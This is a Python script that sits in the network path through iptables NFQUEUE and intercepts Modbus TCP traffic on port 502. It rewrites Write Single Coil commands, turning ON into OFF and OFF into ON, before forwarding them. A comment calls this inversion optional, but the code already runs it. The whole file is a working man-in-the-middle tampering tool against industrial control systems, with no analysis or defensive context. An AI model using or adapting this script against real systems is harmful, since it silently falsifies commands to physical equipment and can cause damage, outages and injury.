from netfilterqueue import NetfilterQueue as nfq
from scapy.all import *
from scapy.layers.inet import *
import scapy.contrib.modbus as mb
import os

IFACE = "wlo1"
QUEUE_NUM = 1

def packet_listener(packet):
    try:
        pl = IP(packet.get_payload())
    except Exception:
        packet.accept()
        return

    # check if TCP port 502 (Modbus)
    if TCP in pl and (pl[TCP].sport == 502 or pl[TCP].dport == 502):
        try:
            # Scapy 2.5.0 uses ModbusADURequest + ModbusPDU05WriteSingleCoilRequest
            if mb.ModbusADURequest in pl:
                modbus_adu = pl[mb.ModbusADURequest]
                # Correct layer name for Write Single Coil function code 0x05
                if mb.ModbusPDU05WriteSingleCoilRequest in modbus_adu:
                    coil = modbus_adu[mb.ModbusPDU05WriteSingleCoilRequest]
                    addr = coil.outputAddr
                    val = coil.outputValue
                    print(f"[MODBUS] {pl.src} -> {pl.dst} WriteSingleCoil addr={hex(addr)} value={hex(val)}")
                    
                    # Optional: invert coil value
                    # to activate inversion, uncomment between arrows
                    # vvvvvvvvvvvvvvvvvvvvvvvvvv
                    if val == 0xFF00:
                         coil.outputValue = 0x0000
                         print(f"[INVERT] Changed 0xFF00 (ON) -> 0x0000 (OFF)")
                    elif val == 0x0000:
                         coil.outputValue = 0xFF00
                         print(f"[INVERT] Changed 0x0000 (OFF) -> 0xFF00 (ON)")
                    # ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
        except Exception as e:
            print(f"[DEBUG] Modbus parsing error: {e}")

    # delete checksums so bytes(pl) recalculates them
    if IP in pl:
        try: del pl[IP].chksum
        except: pass
    if TCP in pl:
        try: del pl[TCP].chksum
        except: pass

    packet.set_payload(bytes(pl))
    packet.accept()

def __setdown():
    os.system(f"sudo iptables -t mangle -D PREROUTING -i {IFACE} -p tcp -j NFQUEUE --queue-num {QUEUE_NUM}")

os.system(f"sudo iptables -t mangle -A PREROUTING -i {IFACE} -p tcp -j NFQUEUE --queue-num {QUEUE_NUM}")
os.system("sudo iptables -L")
queue = nfq()
queue.bind(QUEUE_NUM, packet_listener)

try:
    print(f"[*] Starting packet listener on {IFACE}")
    queue.run()
except KeyboardInterrupt:
    __setdown()
    print("[*] Stopping and cleaning up")
    queue.unbind()
